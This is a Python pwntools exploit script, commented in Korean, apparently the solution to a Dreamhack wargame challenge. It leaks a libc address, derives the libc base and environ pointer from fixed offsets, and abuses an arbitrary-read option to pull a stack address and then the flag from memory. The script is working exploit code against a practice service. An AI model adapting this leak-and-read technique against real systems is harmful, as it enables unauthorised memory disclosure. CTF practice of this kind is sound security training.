#!/usr/bin/env python3
from pwn import *

p = remote('host8.dreamhack.games', 19545)

# stdout 주소 릭
p.recvuntil(b'stdout: ')
stdout_addr = int(p.recvline().strip(), 16)

# 오프셋 적용
# libc_base 계산 시 0x21a780을 사용합니다.
libc_base = stdout_addr - 0x21a780
libc_environ = libc_base + 0x221200

print(f'[*] Leaked stdout: {hex(stdout_addr)}')
print(f'[*] Calculated libc_base: {hex(libc_base)}')

# libc_base가 000으로 끝나는지 확인 (0x...000)
if (libc_base & 0xfff) != 0:
    print("[!] 주의: libc_base가 페이지 단위로 정렬되지 않았습니다.")

# 공격 진행
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'Addr: ', str(libc_environ).encode())

data = p.recvn(6)
stack_addr = u64(data.ljust(8, b'\x00'))
print(f"[+] Stack Addr: {hex(stack_addr)}")

# 플래그 읽기 (stack_addr에서 플래그 위치를 찾습니다)
# stack_addr은 main 함수의 리턴 주소 근처를 가리킨다. 보통 이 근처에 파일 버퍼가 있다.
p.sendlineafter(b'> ', b'1')
p.sendlineafter(b'Addr: ', str(stack_addr - 0x1568).encode())

p.interactive()